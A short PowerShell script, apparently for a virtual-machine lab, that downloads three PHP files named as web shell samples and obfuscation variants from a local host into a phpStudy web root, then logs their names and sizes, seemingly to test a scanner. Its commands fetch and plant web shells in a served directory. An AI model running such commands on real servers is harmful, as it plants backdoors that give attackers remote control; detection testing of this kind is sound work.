New-Item -ItemType Directory -Path 'C:\phpstudy_pro\WWW\vmtest' -Force | Out-Null
$base = 'http://192.168.142.1:8899/'
$dst = 'C:\phpstudy_pro\WWW\vmtest\'
Invoke-WebRequest ($base + 'sample0_original_shell.php') -OutFile ($dst + 's0.php') -UseBasicParsing
Invoke-WebRequest ($base + 'sample1_default_invoke_chr.php') -OutFile ($dst + 's1.php') -UseBasicParsing
Invoke-WebRequest ($base + 'sample12_php_varfunc.php') -OutFile ($dst + 's12.php') -UseBasicParsing
Get-ChildItem $dst | ForEach-Object { $_.Name + ' ' + $_.Length } | Out-File 'C:\scan_files.txt' -Encoding utf8
